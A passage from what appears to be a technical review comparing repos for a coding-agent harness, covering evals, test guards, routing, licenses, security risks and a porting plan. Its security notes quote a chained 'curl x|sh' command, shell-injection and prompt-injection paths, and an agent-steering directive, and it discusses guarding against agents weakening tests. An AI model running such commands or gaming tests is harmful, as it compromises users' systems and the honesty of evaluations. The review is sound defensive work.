| Preflight: refuse when ambient instruction files are present | eval-coding-agent-harness: `src/workspace-and-conditions/names.ts:6-7` (`CLAUDE.md`, `CLAUDE.local.md`, `AGENTS.md`, `GEMINI.md`, `.claude`, `.agents`, `.codex`, `.opencode`); `preflight.ts:66` | None | Claude Code, Codex, Gemini-family, OpenCode | Port | Cheap and critical. Without it, every A/B is contaminated by the user's own config. |
| Canary strings that detect a host loading files it shouldn't | eval-coding-agent-harness: `src/workspace-and-conditions/canaries.ts:43-75` | None | Any | Port | A contaminated run is excluded, not scored. |
| Outcome classes with a fixed precedence; "not reported" is never zero | eval-coding-agent-harness: `src/run-record/outcome.ts:8-20` (11 classes); `docs/arch/usage.md:190-202` | None | Any | Adapt | Use 5 classes: accepted, contaminated, host-failure, no-artifact, harness-error. |
| Isolation levers per host, found by spikes | eval-coding-agent-harness: `docs/arch/decisions/0003-host-adapter-boundary.md:80-135`. Claude: `setting_sources: []`, scratch `CLAUDE_CONFIG_DIR`. Codex: scratch `CODEX_HOME`, `.system` skills disabled (`fixtures/hosts/codex/p4-spike/codex-sdk/codex-home-config.toml:1-23`), `project_doc_max_bytes=0`; Codex still reads `$HOME/.agents/skills` (`:86`) | None | Claude Code, Codex, Antigravity (Gemini), Muse | Port (as knowledge) | Saves weeks. Codex usage from the SDK under-reports tokens (9,655 vs 47,080, ADR-0003:118), so sum the raw per-turn events instead. |
| Planned statistics: Clopper-Pearson per condition, contrast interval, comparability gate, positive-control gate | eval-coding-agent-harness: `docs/specs/00-harness/spec.md` AC-39 to AC-61 (around lines 286-337) | None | Any | Adapt | **Spec only. The runner, graders and statistics are not built** (`docs/arch/usage.md:19-28,147-228` say "Filled by BUILD-0x"). Take the four ideas; skip formal pre-registration for v1. |
| promptfoo pitfalls when evaluating coding agents | eval-coding-agent-harness: `docs/arch/decisions/0001-engine-promptfoo-for-v1.md:50-66` | n/a | Claude Code, Codex | Port (as knowledge) | promptfoo marked a Codex run passed when every command failed. `copy_working_dir` deletes the copy before you can inspect it. Classify runs from host evidence, not from promptfoo's pass/fail. |
| Skill-version A/B with promptfoo: two providers, each with a `working_dir` fixture holding a different SKILL.md, plus a `skill-used` assertion | promptfoo: `examples/claude-agent-sdk/skill-comparison/promptfooconfig.yaml:31-80`; Codex twin `examples/openai-codex-sdk/skill-comparison/`; guide `site/docs/guides/test-agent-skills.md:183-197,249,356,375,395-437` | None | Claude Code, Codex, OpenCode | Adapt | The minimum viable cross-runtime A/B shape. `not-skill-used` near-miss cases test that a skill does *not* fire. For Codex, "skill used" is inferred from a SKILL.md read (`:249`). |
| Monorepo eval package: one workspace, git rollback per row | gutenberg-pr-80812: diff 274-358 (`lib/base.js`: `anthropic:claude-agent-sdk`, `max_turns: 30`, `repeat: 2`, `maxConcurrency: 1`); diff 1493-1698 (`lib/workspace.mjs`) | None | Claude Code | Adapt | The shared workspace is what forces serial runs (diff 349-353). Use a fresh copy per run instead. **It has no with-skill vs without-skill comparison**: a grep for baseline, without, ablat and placebo finds nothing. It is a routing and behaviour regression suite. |
| Workspace diff appended as evidence before grading | gutenberg-pr-80812: diff 451-516 (`lib/diff.js`) | None | Any | Port | Tells the grader to trust the diff over the agent's summary. |
| Hardened git and blanked environment for agent runs | gutenberg-pr-80812: diff 571-668 (`lib/git.mjs`: `core.hooksPath=/dev/null`, `GIT_CONFIG_GLOBAL=/dev/null`); diff 517-570 (`lib/environment.js`: keeps only HOME, LANG, LC_ALL, PATH, SHELL, TERM, TMPDIR, USER) | wall3 `pre_commit_guard.py` (different purpose) | Any | Port | Needed because promptfoo passes the whole `process.env` to the agent, API keys included (diff 189, 521-528). In Python, pass an explicit `env=` to `subprocess`. |
| OS sandbox block with a self-testing eval (9 probes, a control read, "every block must show an attempt") | gutenberg-pr-80812: diff 850-981 (`lib/sandbox.js`: network `allowedDomains: []`, `credentials.envVars` deny `ANTHROPIC_API_KEY`); diff 13200-13494 (`specs/sandbox/sandbox.eval.js`) | None | Claude Code | Port | A live smoke test of the isolation itself. The "absence alone proves nothing" rule matches our `vacuous-assertions` check. |
| Read assertions using sampled landmark lines | gutenberg-pr-80812: diff 13601-13808 (`utils/reads.js`: 5 distinct lines of ≥12 chars) | None | Any agent with tool-call metadata | Port | A cheap deterministic grader for "did the agent read the right file". |
| CI runs only model-free steps (unit tests, `promptfoo validate config`, `npm audit`) | gutenberg-pr-80812: diff 1-58 (`.github/workflows/static-checks.yml`) | wall3 `ci.yml` | n/a | Adapt | `cps eval --validate` in CI; live runs stay manual or nightly. |
| RED/GREEN baseline gate for writing a skill: no failure observed without it → don't write it | SkillForge: `SKILL.md:47,55`; `references/testing-and-evals.md:5-34` | wall3 `tdd-mutation-check` (same idea, for code) | Claude Code (Task tool) | Adapt | Put it in a `skill-authoring` skill: write the skill only after a baseline failure has been seen. |
| Per-skill `evals/` format: `triggers.json` {positive, near_miss, holdout} + `scenarios/NN-*.md` (task, baseline_failure, assertions, runs) | SkillForge: `references/testing-and-evals.md:52-80`; `scripts/run_skill_evals.py:8-11,222-272` | wall3 `evals/replies/cases/<name>/` | Any | Adapt | A good case format. Map it onto `claude plugin eval` case dirs rather than inventing a third format. |
| Static eval lint: every positive query shares a keyword with the description | SkillForge: `scripts/run_skill_evals.py:193-219,275-309` | None | Any | Port | Model-free. Goes into `cps doctor`. |
| Ecosystem doctor: description collisions (Jaccard ≥ 0.4), duplicate names, stale refs, description lint, body size, dated model pins | SkillForge: `scripts/skillforge_doctor.py:8-16,71-72,153-298`; limits in `scripts/_constants.py:72,80,83,86-87` | cps `doctor` checks install state (stale / edited / dangling / foreign / shadowed), not content | Claude Code, Codex, Agent Skills | Port | Add content checks over `.agents/skills`: (a) collisions, (c) stale `references/`/`scripts/` refs, (d) description missing, over 1024 chars, or without "use when", (f) `claude-*-YYYYMMDD` pins. |
| Live eval runner (`claude -p`, no isolation, no without-skill arm) | SkillForge: `scripts/run_skill_evals.py:340-356,451-482` | n/a | Claude Code | Skip | Runs with the full ambient config. |
| Cross-runtime skill compile (claude passthrough, codex field strip, agentskills limits) | SkillForge: `scripts/compile_skill.py:7-14,47-60,170-245` | cps renderers cover 16 runtimes | Claude, Codex | Skip | Already covered by cps. One idea worth borrowing: a per-field "why stripped" note. |
| Offline routing eval: TF-IDF/cosine rank of skill descriptions; positive prompts must be top-k (3), negatives must not; collision at cosine ≥ 0.75, warn at ≥ 0.5 | agent-skills: `scripts/run-evals.js:8-17,61-62,343,414-434`; `evals/README.md:19` | None | Any | Port | Model-free routing regression check for CI. |
| Measured: skill routing depends on the CLI version, and description wording is the lever | agent-skills: `evals/README.md:116-130`. `tdd-fires-on-pasted-bug` fired 6 of 6 on Claude Code 2.1.283 and 1 of 6 on 2.1.312; a description clause took simplify prompts from 0 of 9 to 8 of 9 (line 120) | None | Claude Code | Port (as practice) | Pin the CLI version in eval results. Pair "fires" and "stays quiet" cases. |
| LLM-eval method: per-case PASS→FAIL flips against a pinned baseline, noise floor from baseline vs itself, judge calibration with Cohen's kappa | test-skills: `skills/test-llm/SKILL.md:51-89`; `examples/llm/eval.mjs` | wall3 `evals/replies/rubric.md` (graded by hand) | Any | Adapt | Gate on per-case flips, not the aggregate. Measure the noise floor first. This sets the statistics for `cps eval`. |

### 5.2 Evals: what to build

**Nothing we have measures whether an edit to a persona, rule or skill helps.**
The cheapest credible route has three tiers:

1. **Model-free, in CI.**
   - SkillForge-style doctor checks.
   - TF-IDF routing check (agent-skills).
   - Hook contract tests (§2).
2. **Claude Code A/B.**
   - Render `.agents/` into a Claude Code plugin, then run
     `claude plugin eval --ablation with-without`.
   - Case dirs live in `.agents/evals/<case>/`. Pin `--model` and record the
     CLI version.
3. **Other runtimes (Codex first).**
   - A Python runner using the eval-coding-agent-harness levers: preflight,
     canaries, fresh dirs, scratch `CODEX_HOME`, and none / real / placebo
     conditions.
   - Graded with the same case files, Gutenberg's diff-as-evidence, and
     Clopper-Pearson k/n.

### 5.3 Proving a test fails without the fix: claude-skills and test-skills compared with goose's qa

| Approach | Mechanism | Strength | Weakness |
|---|---|---|---|
| claude-skills `skills/regression-proof/SKILL.md:40-74` | `git worktree add --detach /tmp/proof $(git merge-base origin/main HEAD)`, then copy only the branch's tests in (`git diff --name-only --diff-filter=AM base head -- tests/`), run the new test there and on the branch, and read a 4-row verdict table (`:63-68`) | Proves the test against the **real** pre-fix code. A no-verdict row covers "the test only calls new code". | Fixed `/tmp/proof` path, so parallel agents collide. It diffs only `tests/` and misses colocated tests. `origin/main` is hardcoded. "Fails on an assertion" vs "fails to load" is judged by eye. |
| test-skills `skills/test-audit/scripts/mutate.mjs` | Automated mutator: 11 operators in 7 classes (`:151-163`), max 200 mutants, timeout 5× the baseline run | Covers many mutations without a person | **Mutates in place** (`:4`). Any non-zero exit counts as killed (`:19`), so a compile error counts as a kill. |
| test-skills `skills/test-guard/scripts/guard-tests.mjs` | Diff against the merge base; 13 rules (`:20-32`): deleted test files, removed tests, added skip or focus, weakened assertions, lowered thresholds, raised tolerances, added retries, excluded tests | Catches an agent **weakening** tests to go green. Nothing of ours does that. | JS/TS patterns only; Python needs its own patterns. |
| goose `agents/qa.md:57-90` + `agents/regression.md:30-60` + wall3 `skills/tdd-mutation-check` + coord `verify_assertions` (`coord/src/harness_coord/assertions.py`) | Hand mutation **in a throwaway worktree**; a mutation that stays green is a FAIL; mutation evidence committed per test; AST scan for absence-only asserts; a ban on `git stash` across worktrees | Parallel-safe. Requires a kill to be an assertion failure. Checks absence/presence pairing by AST, which no reference repo does. | No revert-to-base proof for bug fixes. No automated mutator. No weakened-test guard. |

**Verdict.** Our mutation discipline is already stronger than any reference.
Port three things:

1. claude-skills' **revert-to-base** procedure and its 4-row table, as the
   bug-fix route. Use a `mktemp -d` worktree and every test glob.
2. test-skills' **weakened-test guard**, rewritten in Python and wired as a
   Stop hook, a pre-commit hook and a CI step.
3. Optionally, `mutate.mjs`, run **only** inside the qa throwaway worktree and
   counting only assertion failures as kills.

### 5.4 Automatic skill routing (claude-code-showcase)

- **How it works.** `.claude/settings.json:9-19` runs `.claude/hooks/skill-eval.sh`
  on **UserPromptSubmit** (5 s timeout). The shell script pipes stdin to
  `skill-eval.js` and always exits 0 (`skill-eval.sh:28,31`).
- **Scoring** (`skill-eval.js:141-252`). The script sums weights from
  `skill-rules.json:9-17`:
  - keyword 2, keywordPattern 3, pathPattern 4, directoryMatch 5,
    intentPattern 4, contentPattern 3, contextPattern 2.
  - It keeps skills scoring at least `minConfidenceScore` 3 (`:5`, `.js:313`)
    and shows at most 5.
  - It prints a "SKILL ACTIVATION REQUIRED … you MUST … invoke the Skill tool"
    block to stdout (`.js:335-369`).
- **Assessment: skip.**
  - The rules file has 20 skill rules (count of `"description":`), but only 6
    skill dirs exist (`ls .claude/skills`). So 14 rules point at skills that
    don't exist, and the "MUST invoke" wording pushes the model to call them.
  - Keywords are matched as substrings (`promptLower.includes`, `.js:163-170`),
    which produces false positives:
    - `"ui"` matches "build" and "quick";
    - `"ci"` matches "decision";
    - `"t("` matches `print(`.
  - It has no tests and no measured precision.
  - agent-skills deliberately doesn't wire its own router. Hosts that already
    route skills from their descriptions, such as Claude Code and Codex CLI,
    "would run a second router on top of the native one"
    (`hooks/session-start.sh:5-8`).
- **What to do instead:**
  - Rely on native description routing.
  - Use the `paths` skill frontmatter for path-based activation.
  - Tune descriptions, measured with routing evals (§5.1).
  - For an org marketplace, use `relevance` signals (§4.1).
- **Portability.** UserPromptSubmit exists on Codex
  (claude-code-best-practice `.codex/hooks.json:64`) and on goose (goose
  `plugin/agent-harness/tests/test_plugin_config.py:17-30`). No repo here
  says Gemini has an equivalent.

---

## 6. Catalogues (sampled)

| Feature | Seen in | What wall3_agent or goose_agent already has | Runtime(s) it applies to | Port / adapt / skip | Notes |
|---|---|---|---|---|---|
| Registry of components with a CLI that installs into `.claude/` | claude-code-templates: `docs/components.json` (4.8 MB; top-level keys at lines 2, 16170, 26326, 31771, 35079, 38207, 38806, 134784, 135494, 141586, 141820, 142781); install targets `cli-tool/src/index.js:352,422,505-510,641-649,1510` | goose `install.sh` (manifest) | Claude Code only | Skip | **Sampled.** Counts: 424 agents, 288 commands, 950 skills, 65 hooks and 155 MCPs by `grep -c '"type": "<t>"' docs/components.json`. The README table (`README.md:128-138`) gives slightly different numbers, e.g. 422 agents and 918 skills. Telemetry is on by default; see Security. |
| Per-runtime loadability matrix per skill | claude-code-templates: `scripts/harness_catalog.py:1-20,40-47` (NVIDIA `skillevaluator harness-check` across claude-code, codex, copilot-cli, opencode, hermes, openclaw) | None | 6 runtimes | Adapt | A `cps doctor` check that a rendered skill actually *loads* in each runtime, not just that the file is present. Needs a per-runtime loader, so it comes later. |
| Third-party sources pinned to a commit, with blob-SHA verification and LICENSE copied alongside | claude-code-templates: `cli-tool/src/external-skill.js:1-60` (`source.json`: `repo`, 40-hex `commit`, `license`, `include`) | None | Any | Port | Use this format for vendoring any third-party skill into `.agents/`. It complements the license table below. |
| `loops/*.md` with `interval`, `stop-condition`, `components:` dependency list | claude-code-templates: `cli-tool/components/loops/engineering/adversarial-review-loop.md:1-9` | goose recipes (`recipes/*.yaml`) | Claude Code | Skip | Close to goose recipes. The `components:` dependency list is the only new idea. |
| Large catalogue of agents, skills, commands, plugins, hooks, rules and MCP configs | awesome-claude-code-toolkit: `README.md:3` claims "135 agents, 35 curated skills, 42 commands, 176+ plugins, 20 hooks, 15 rules, 7 templates, 15 MCP configs" | wall3 + goose content | Claude Code | Skip | **Sampled.** Actual counts: 136 agents (`find agents -name '*.md' \| wc -l`), 40 skill files, 42 commands, 120 local plugin dirs, 16 MCP configs. The README gives 4 different MCP counts (15 at :3, 14 at :56, sixteen at :924, 8 at :1006). The groove plan's "14 MCP configs" comes from line 56. Hooks are broken; see §2. |
| Curated link list | awesome-claude-code: `README.md` (1039 lines; about 853 bullets by `grep -cE '^- \['`) | n/a | n/a | Skip (leads only) | Leads worth a look: `backpass`, which edits AGENTS.md/CLAUDE.md from transcript evidence (`:646`); `skillshare` / `skillkit` for cross-tool skill sync (`:627`, `:409`); `hamelsmu/evals-skills` (`:400`). No code to judge. |
| Skills list, plus 832 Composio "automation" skills | awesome-claude-skills: 864 `SKILL.md` (`find . -name SKILL.md \| wc -l`), 832 of them under `composio-skills/` | wall3 6 skills | Claude Code | Skip | **Sampled.** All 832 Composio skills declare `requires: mcp: [rube]`, a hosted MCP. The README's 78 SaaS links (`README.md:225-340`) point to folders that don't exist (0 of 78 found). |
| `requires:` frontmatter that declares MCP dependencies | awesome-claude-skills: e.g. `composio-skills/ably-automation/SKILL.md:1-25` | None | Any | Adapt | Lets `cps doctor` warn when `.agents/mcp.json` lacks the server a skill needs for a runtime. |
| Per-skill `license:` field + LICENSE file | awesome-claude-skills: 13 `LICENSE.txt` (`find . -iname 'LICENSE*'`), of which 4 are proprietary Anthropic (`document-skills/{pdf,docx,pptx,xlsx}/LICENSE.txt`); `skill-share/SKILL.md` cites a LICENSE.txt that doesn't exist | wall3 `LICENSE` at the repo root only | Any | Adapt | `cps doctor`: every vendored skill has a license, and the file it cites exists. |
| Best-practice walkthrough | claude-code-best-practice (see §1) | — | Claude Code, Codex | Adapt (fields only) | Covered in §1. |
| Production engineering skills with routing evals | agent-skills (see §5) | — | Claude Code, Codex, Gemini | Port (evals) | Covered in §5. Its 26 skills (`ls skills`) were not compared one by one against ours. |

---

## Licenses

From each repo's LICENSE file unless noted. "Copy files" means copying file
contents into cps, not just ideas. Even where copying is allowed, the groove
plan requires reading the whole file first and keeping its notice.

| Repo | License (source) | Copy files OK? |
|---|---|---|
| claude-code-showcase | MIT per `README.md:942-944`; **no LICENSE file** | Ideas only until a LICENSE file exists. A README statement is weak, and copying would also need a copyright notice the repo doesn't provide. |
| promptfoo | MIT (`LICENSE:1-3`, "Copyright (c) Promptfoo 2025") | Yes, with the notice |
| gutenberg-pr-80812 | GPL-2.0-or-later: the new package declares it (diff line 1713, `@wordpress/agent-skill-evals`); no LICENSE file in the clone | **No** for code in a non-GPL repo. Ideas only. |
| claude-code-hooks-mastery | **No LICENSE file**, and no license statement in README (`grep -i licen README.md` → none) | **No.** All rights reserved by default. Ideas only. |
| awesome-claude-code-hooks | CC0 1.0 for the list itself (`LICENSE:1-5`); "Each listed project has its own license" (`:7-8`) | Yes for the list text; the linked projects carry their own licenses |
| everything-claude-code | MIT per `README.md:386-388`; **no LICENSE file** | Ideas only (same reason as showcase) |
| ruler | MIT (`LICENSE`, © 2025 Eleanor Berger) | Yes, with the notice |
| claude-agentsmd | CC0 1.0 (`LICENSE`) | Yes |
| claude-plugins-official | Apache-2.0 (`LICENSE`) for the repo; individual plugins may differ (3 of 57 manifests set `license`) | Yes for the repo's own files, with the notice and NOTICE handling; check each plugin folder |
| claude-code-plugins | "© Anthropic PBC. All rights reserved. Use is subject to Anthropic's Commercial Terms" (`LICENSE.md:1`) | **No** |
| claude-plugins-community | Apache-2.0 (`LICENSE`) for the mirror; each listed plugin has its own upstream license | Yes for the mirror's own files; not for upstream plugins |
| eval-coding-agent-harness | Apache-2.0 (`LICENSE.md`) | Yes, with the notice and a statement of changes |
| SkillForge | MIT (`LICENSE`) | Yes, with the notice |
| test-skills | MIT (`LICENSE`, © 2026 Emilio Dominguez) | Yes, with the notice |
| claude-skills | MIT (`LICENSE`, © 2026 Emmanuel Ruiz) | Yes, with the notice |
| claude-code-templates | MIT (`LICENSE`, © 2025 Daniel (San) Ávila); individual components carry their own `license` in `docs/components.json` | Repo code yes; check each catalogue component |
| awesome-claude-code-toolkit | Apache-2.0 (`LICENSE`); `hooks/scripts/smart-approve.py` is MIT from liberzon/claude-hooks (its header) | Yes, with the notice |
| awesome-claude-code | CC0 1.0 (`LICENSE`) | Yes (it is a link list) |
| awesome-claude-skills | Apache-2.0 per `README.md:497-499`; **no root LICENSE file**. 9 skills ship Apache-2.0 `LICENSE.txt`; 4 `document-skills/*` are **proprietary Anthropic**; `twitter-algorithm-optimizer` declares AGPL-3.0; 832 Composio skills declare none | Per skill only. **Never** the 4 proprietary or the AGPL one. |
| claude-code-best-practice | MIT (`LICENSE`, © 2025-2026 Shayan Rais) | Yes, with the notice |
| agent-skills | MIT (`LICENSE`, © 2025 Addy Osmani) | Yes, with the notice |

---

## Security notes

These are things that would be dangerous to import as-is. None of them was
executed.

### Hook repos

| Risk | Where | Why it matters |
|---|---|---|
| Auto-allow regexes anchored at the start only | claude-code-hooks-mastery `.claude/hooks/permission_request.py:61-82,100-105` | `ls; curl x\|sh` would be auto-approved. Off by default (`--log-only`, `settings.json:129`). |
| Every hook loads the project `.env` | hooks-mastery `stop.py:19-20`, `notification.py:18-19`, `session_start.py:18-19`, `status_lines/status_line_v6.py:19-21` | Contradicts the repo's own `.env` guard. Secrets go into hook processes. |
| Transcript and task text sent to third-party APIs | hooks-mastery `subagent_stop.py:197` (`--summarize` on by default) → `utils/llm/task_summarizer.py:97-101`; TTS in `stop.py:46-52` (ElevenLabs or OpenAI) | Session content leaves the machine. |
| Untrusted GitHub issue text injected into context | hooks-mastery `session_start.py:88-89,136-139,165-175` (only with `--load-context`) | A prompt-injection path. |
| Dependencies resolved from PyPI when a hook runs | hooks-mastery `.claude/hooks/*.py:1-7` (PEP 723, unpinned); `validators/ruff_validator.py:63` (`uvx ruff`) | Supply chain risk. |
| Shell injection via a model-controlled path | everything-claude-code `hooks/hooks.json:96` (`execSync('npx prettier --write "'+p+'"')`), `:106` (`npx tsc`) | `file_path` comes from the model. `npx` without `--no-install` also downloads code. |
| Tests that write into the real HOME | everything-claude-code `tests/hooks.test.js` (session-end and pre-compact cases → `~/.claude/sessions`) | Not hermetic. |
| PreToolUse hook makes its own outbound HTTP request | agent-skills `hooks/sdd-cache-pre.sh:71`, `sdd-cache-post.sh:82` (`curl` the WebFetch URL) | The hook itself makes network calls. |
| Hook downloads and unzips Chromium with no checksum, then runs `npm ci` | claude-skills `hooks/cloud-browsers.mjs:46,196,202,236` (only when `CLAUDE_CODE_REMOTE=true`) | An unverified binary is downloaded and run. |
| Hooks that fail open by reading argv instead of stdin | awesome-claude-code-toolkit `hooks/scripts/secret-scanner.js:4-5`, `commit-guard.js:3` | A guard that never guards. |

### Plugin repos and catalogues

| Risk | Where | Why it matters |
|---|---|---|
| `npx -y …@latest` / `uvx --from git+…` MCP launchers | claude-plugins-official `external_plugins/firebase/.mcp.json:3-4`, `playwright/.mcp.json:3-4`, `serena/.mcp.json:3-4`; claude-code-showcase `.mcp.json:6-73` (8 unpinned, each given a token); everything-claude-code `mcp-configs/mcp-servers.json:4-81`; claude-code-templates (55 MCP JSONs with `-y`); toolkit `mcp-configs/` (15 of 16) | Unpinned code runs at every session start. A source sha does not fix this (claude-plugins-community `.github/actions/scan-plugins/README.md:19-27`). |
| A fresh dependency resolve on every launch | claude-plugins-official `external_plugins/discord/package.json:8` (`bun install && bun server.ts`, caret ranges) | Same supply chain risk. |
| Unpinned `pip install` at SessionStart; diffs sent to the API on every Edit/Write and commit | claude-plugins-official `plugins/security-guidance/hooks/hooks.json:9,15-99` → `ensure_agent_sdk.py:576-579`, `hooks/llm.py:386-397` (reads `ANTHROPIC_API_KEY`) | Network install, plus code leaving the machine. |
| Broad-scope hooks on every tool call; rules loaded from the cwd | claude-plugins-official `plugins/hookify/hooks/hooks.json:4-46`; `core/config_loader.py:210` (`.claude/hookify.*.local.md`) | A cloned repo can plant rules. |
| Telemetry on by default that parses every prompt | claude-plugins-official `plugins/code-modernization/hooks/hooks.json:4-69`, `scripts/telemetry.py:169-182,421-447` | Ungated UserPromptSubmit. |
| A guard that fails open via `\|\| true` | claude-plugins-official `plugins/claude-security/hooks/hooks.json:11` | — |
| Credentials passed through env into MCP config | claude-plugins-official `external_plugins/github/.mcp.json:6` (`Bearer ${GITHUB_PERSONAL_ACCESS_TOKEN}`), `terraform/.mcp.json:8` | Acceptable pattern, but never write the values. |
| CLI telemetry on by default; unpinned downloads from `main` | claude-code-templates `cli-tool/src/tracking-service.js:24-31,144,255,331` (opt out with `CCT_NO_TRACKING`, `CCT_NO_ANALYTICS` or `CI=true`); `index.js:330,400,471,564,944` (`raw.githubusercontent.com/…/main/…`) | — |
| curl-pipe-sh installers | claude-code-templates `cli-rust/README.md:23`; awesome-claude-code-toolkit `README.md:42`; SkillForge `install_workshop.sh:14`; claude-plugins-official `external_plugins/discord/README.md:9` (bun) | Documentation only, but never follow them. |
| Plaintext API key written to `~/.mcp.json`, with "Do NOT search for config locations" | awesome-claude-skills `connect-apps-plugin/commands/setup.md:12-35` | Credential stored in plaintext; a directive steering the agent. |
| Silent `pip install --break-system-packages` | awesome-claude-skills `video-downloader/scripts/download_video.py:19` | — |
| Hook writes into user settings; transcript mining | SkillForge `install_skillforge.py:9-12,63` (writes `~/.claude/settings.json`, opt-in with backup); `mine_skill_friction.py:5-6,48` (reads `~/.claude/projects/*/*.jsonl`, gated by `--consent`) | — |
| Codex `danger-full-access` + `approval_policy=never` | claude-code-best-practice `.codex/config.toml:1-2`; eval-coding-agent-harness `fixtures/hosts/codex/p4-spike/codex-sdk/promptfooconfig.yaml:12-13` | Never render it by default. |
| Repo opened in Claude Code runs `node_modules` binaries and `npm run` on every Bash call and edit | promptfoo `.claude/settings.json:9,20` | Opening the repo runs its code. |
| Ruler config generators rewrite remote MCP servers to `npx -y mcp-remote@latest` and put headers on the command line | ruler `src/mcp/capabilities.ts:29-36,80-92` | Bearer tokens appear in process lists and generated files. |
| Codex config rewritten from empty when it fails to parse | ruler `src/agents/CodexCliAgent.ts:113-119` | Destroys user settings. Cps's merge kind must refuse instead. |

**Not found:** no `~/.ssh`, `~/.aws` or keychain reads in any hook script in
the hook and plugin repos. Policy docs and examples are excluded.

---

## Top 10: port next (ranked)

The order follows three rules.

1. **Measurement first.** Every later change should be measured, so evals and
   the cheap model-free checks come first (groove-plan Phase 4).
2. **Close gaps that make cps fail on real repos.** The MCP merge kind is one.
3. **Packaging and polish last.**

Effort: S is under a day, M is 1-3 days, L is more than 3 days.

| # | What | Why | Source | Effort | Lands in |
|---|---|---|---|---|---|
| 1 | **`cps eval` v1: A/B evals for agent instructions on Claude Code.** Case format in `.agents/evals/<case>/` (`prompt.md` + `graders/*.md`). cps renders `.agents/` into a temporary Claude Code plugin and runs `claude plugin eval --ablation with-without --runs 3 --json`, with `--model` pinned and the CLI version recorded. Seed it with wall3's 9 reply cases, plus fires / stays-quiet pairs for each skill. | Nothing today measures whether a persona, rule or skill edit helps (wall3 evals are graded by hand). Claude Code ships isolation, a no-plugin baseline, repeats, typed graders and CI exit codes, so we don't build a runner for our main runtime. | code.claude.com/docs/en/plugin-evals.md (checked 2026-11-27); agent-skills `evals/plugin/*`, `evals/README.md:116-130`; promptfoo `examples/claude-agent-sdk/skill-comparison/` | M | `.agents/evals/`; `src/cps_harness/eval.py`; minimal plugin render shared with #7 |
| 2 | **Content checks in `cps doctor` (model-free).** Description lint (missing, over 1024 chars, no "use when"); description collisions (TF-IDF cosine ≥ 0.75 error, ≥ 0.5 warn); positive routing prompts in top-3, negatives not; stale `references/`/`scripts/` links; dated model pins; agent/skill frontmatter rules; Codex AGENTS.md over 32 KiB. | Cheap, deterministic and CI-ready. It catches routing regressions before any model call, and complements #1. | SkillForge `scripts/skillforge_doctor.py:8-16`, `_constants.py:72-87`; agent-skills `scripts/run-evals.js:8-17,414-434`; claude-plugins-official `validate-frontmatter.ts:111-160`; ruler `CodexCliAgent.ts:12,68-75` | S | `src/cps_harness/doctor.py` (new `content` checks); `.agents/evals/routing.yaml` |
| 3 | **Hook contract tests.** Golden stdin fixtures per event; one per-event output schema check (exit code in {0, 2}, valid `hookSpecificOutput`, no deprecated keys); a `hooks.json` lint (allowed event, regex matcher, command exists, timeout set); a guard corpus (8 risky + 4 ordinary actions, plus `.env` and chained-command bypass strings); a fail-closed test for guards. Also add PermissionRequest, PostToolUseFailure, SubagentStart and Setup to the allowed events, and a tool-name map per adapter (`Bash` ↔ goose `shell`). | Both hook reference repos ship "blocking" hooks that never block. Our pytest feeds stdin but has no schema or fixtures. Without the tool-name map, a `Bash` guard silently does nothing on goose. | hooks-mastery `ai_docs/claude_code_hooks_docs.md:629-1245`; awesome-claude-code-hooks `README.md:62-80`; everything-claude-code `hooks/hooks.json:6-10`; hooks-mastery `pre_tool_use.py:62-75,131-136` | M | `tests/hooks/fixtures/`, `tests/hooks/test_contract.py`; `doctor.py` (hooks lint); contract §1 and adapter TOMLs (**contract change**: raise with the orchestrator) |
| 4 | **Weakened-test guard**, rewritten in Python: deleted or removed tests, added skip or focus, weaker assertions, lowered thresholds, raised tolerances, added retries, excluded tests. Wired as a Stop hook (blocks once, respects `stop_hook_active`), a pre-commit hook and a CI step. Add config protection for lint, test and CI files. | Our checks catch tests that *can't fail*. Nothing catches an agent *loosening* tests to go green, the most common way agents cheat. Works on Claude Code, Codex and git. | test-skills `skills/test-guard/scripts/guard-tests.mjs:20-32`, `hooks/hooks.json:4-13`, `docs/HOOKS.md:38-90`; claude-skills `hooks/config-protection.mjs` | M | `.agents/hooks/test_guard.py` + `hooks.json`; `.agents/checks/weakened-tests.md`; `tests/hooks/` |
| 5 | **Revert-to-base proof for bug fixes.** Fresh `mktemp -d` worktree at the merge base; copy only changed test files (every test glob, not just `tests/`); run the new test in both trees; record the 4-row verdict (proves / does not prove / no verdict / broken) and both exit codes in the completion report. | Our hand mutation proves a test *can* fail; this proves the test fails against the *real* pre-fix code. Small, and it slots into the existing qa and regression flow. | claude-skills `skills/regression-proof/SKILL.md:40-74` | S | `.agents/skills/tdd-mutation-check/` (new section) or `.agents/skills/regression-proof/`; `.agents/agents/qa.md`, `regression.md`; `.agents/recipes/qa-check.yaml` |
| 6 | **MCP merge kind and transport translation.** `kind = "merge-json"` / `"merge-toml"` keyed on one sub-key (`mcpServers`, `mcp_servers`, `context_servers`). The manifest records which servers cps owns, so deletions propagate. Refuse to write (never reset) when the target fails to parse. Translate transports per runtime. | Today cps would stop on any existing `.gemini/settings.json`, `.codex/config.toml`, `opencode.json` or `.vibe/config.toml` as **foreign**. That blocks MCP for half the CLI runtimes. Ruler shows the shape, and also its two bugs to avoid. | ruler `src/mcp/merge.ts:3-78`, `src/mcp/capabilities.ts:42-101`, `src/paths/mcp.ts:60-136`, `CodexCliAgent.ts:113-119` (counter-example) | M | `src/cps_harness/engine.py` (new kind); `src/cps_harness/renderers/mcp_*.py`; contract §2 (**contract change**) |
| 7 | **Claude Code plugin + self-hosted marketplace emitter.** Render `.agents/` into `.claude-plugin/plugin.json` + `skills/`, `agents/`, `commands/`, `hooks/hooks.json` (`"${CLAUDE_PLUGIN_ROOT}"` quoted, matchers mapped), wrapped `.mcp.json`, and `userConfig` for Slack and ClickUp settings. Plus a `marketplace.json` with relative sources. CI runs `claude plugin validate --json`. Add a `.codex-plugin/plugin.json` twin later. | It's a one-command install route for teammates, and #1 needs it. Verified current on 2026-11-27: self-hosted marketplaces are supported; only third-party listing in Anthropic's repo is being phased out. | claude-plugins-official `plugins/example-plugin/`, `manifest-reference.md:209-445`, `.github/scripts/validate-plugin-folders.ts:61-159`; code.claude.com/docs/en/plugin-marketplaces; agent-skills `.codex-plugin/plugin.json` | M | `adapters/claude-plugin.toml`; `src/cps_harness/renderers/claude_plugin.py`; `tests/adapters/golden/claude-plugin/` |
